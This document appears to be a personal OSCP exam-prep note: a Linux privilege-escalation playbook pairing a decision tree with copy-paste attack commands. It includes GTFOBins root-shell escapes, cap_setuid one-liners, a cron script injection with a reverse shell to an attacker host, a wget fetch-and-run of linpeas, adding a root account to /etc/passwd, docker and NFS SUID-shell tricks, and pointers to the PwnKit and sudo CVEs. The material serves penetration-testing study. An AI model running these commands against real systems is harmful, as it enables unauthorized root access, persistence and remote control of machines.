---
tags: [oscp, privesc, linux, playbook, cheatsheet]
aliases: [Linux PrivEsc Playbook, Linux PrivEsc Cheatsheet]
---

# :LiTarget: Linux PrivEsc Playbook & Cheatsheet

Back to [[00 - Linux PrivEsc MOC]]

Decision flow + copy-paste commands. Deep dives linked throughout.

## :LiCompass: Decision tree

> [!abstract] Low-priv shell → root
> 1. **`sudo -l`** → runnable-as-root binary? → **GTFOBins** → [[03 - Sudo and SUID SGID]]
> 2. **SUID** binary abusable? → GTFOBins SUID → [[03 - Sudo and SUID SGID]]
> 3. **`getcap`** dangerous capability? → [[05 - Linux Credentials and Capabilities]]
> 4. **Cron** job writable / PATH / wildcard? → [[04 - Cron PATH and Writable Files]]
> 5. **Writable `/etc/passwd`** / readable `/etc/shadow`? → [[04 - Cron PATH and Writable Files]]
> 6. **Credentials** in history/config/.ssh/backups? → reuse / `su` → [[05 - Linux Credentials and Capabilities]]
> 7. **Groups** docker/lxd/disk, **NFS** no_root_squash? → [[06 - Kernel NFS Docker and Misc]]
> 8. **pkexec/sudo CVE**, then kernel exploit (last resort) → [[06 - Kernel NFS Docker and Misc]]
> 9. Any hashes/keys found → [[00 - Password Attacks MOC|Password Attacks]]

## :LiZap: First-contact enumeration (paste block)

```bash
id; sudo -l 2>/dev/null

uname -a; cat /etc/os-release

:: SUID
find / -perm -4000 -type f 2>/dev/null

:: capabilities
getcap -r / 2>/dev/null

cat /etc/crontab; ls -la /etc/cron.*

ls -la /etc/passwd /etc/shadow

find / -writable -type d 2>/dev/null | grep -vE "^/proc|^/sys" | head

cat ~/.bash_history 2>/dev/null

ls -la ~/.ssh 2>/dev/null

cat /etc/exports 2>/dev/null
```

## :LiBot: Automated
```bash
:: On Kali: python3 -m http.server 80
wget http://<KALI>/linpeas.sh -O /tmp/lp.sh && chmod +x /tmp/lp.sh && /tmp/lp.sh

:: watch cron/processes live
./pspy64

./linux-exploit-suggester.sh
```

## :LiLockOpen: sudo / SUID (GTFOBins one-liners)
```bash
sudo find . -exec /bin/sh \; -quit

sudo vim -c ':!/bin/sh'

sudo awk 'BEGIN {system("/bin/sh")}'

sudo python3 -c 'import os;os.system("/bin/sh")'

:: then !/bin/sh
sudo less /etc/profile

:: SUID (note -p)
./bash -p

./find . -exec /bin/sh -p \; -quit
```

## :LiDna: Capabilities
```bash
:: cap_setuid
/usr/bin/python3 -c 'import os;os.setuid(0);os.system("/bin/bash")'

perl -e 'use POSIX;setuid(0);exec "/bin/bash";'
```

## :LiAlarmClock: Cron → root
```bash
:: writable root script
:: wait → /tmp/rb -p
echo 'cp /bin/bash /tmp/rb && chmod +s /tmp/rb' >> /path/root.sh

:: reverse shell
echo 'bash -i >& /dev/tcp/<KALI>/443 0>&1' >> /path/root.sh
```

## :LiPencil: Writable /etc/passwd
```bash
openssl passwd -1 -salt x pass123

echo 'r00t:<HASH>:0:0:root:/root:/bin/bash' >> /etc/passwd

su r00t
```

## :LiUsers: Groups
```bash
:: docker
docker run -v /:/mnt --rm -it alpine chroot /mnt sh

:: disk
:: cat /etc/shadow
debugfs /dev/sda1
```

## :LiSatelliteDish: NFS no_root_squash
```bash
:: kali (root): mount, drop SUID shell; target: run it
mount -o rw,vers=3 <TARGET>:/share /mnt/nfs

printf '#include<stdlib.h>\nint main(){setgid(0);setuid(0);system("/bin/bash -p");}' > /mnt/nfs/s.c

:: on target: /share/s
gcc /mnt/nfs/s.c -o /mnt/nfs/s && chmod +s /mnt/nfs/s
```

## :LiKey: Reuse creds
```bash
:: try found passwords
su root

su <user>

ssh -i id_rsa user@host
```

## :LiShell: Shell upgrade
```bash
python3 -c 'import pty;pty.spawn("/bin/bash")'

:: Ctrl-Z; stty raw -echo; fg; export TERM=xterm
```

## :LiBomb: Userland/kernel CVEs (safer first)
```bash
:: PwnKit CVE-2021-4034
ls -la /usr/bin/pkexec

:: Baron Samedit CVE-2021-3156 if < 1.9.5p2
sudo --version

:: kernel: match uname -a exactly before running anything
```

## :LiTimer: Exam discipline
> [!warning] Methodical beats lucky
> - `sudo -l`, SUID, `getcap`, cron first — most exam roots are here.
> - GTFOBins is the answer key for sudo/SUID binaries.
> - Kernel exploits **last** — they can panic the box.
> - **Screenshot `id`/`hostname`** before & after for proof.
> - Any password → reuse (`su`, SSH, other hosts).
> - Log every change (passwd edits, cron edits) for cleanup + report.

## :LiLink: Full notes
[[01 - Linux Enumeration Methodology]] · [[02 - Reading linPEAS Output]] · [[03 - Sudo and SUID SGID]] · [[04 - Cron PATH and Writable Files]] · [[05 - Linux Credentials and Capabilities]] · [[06 - Kernel NFS Docker and Misc]]
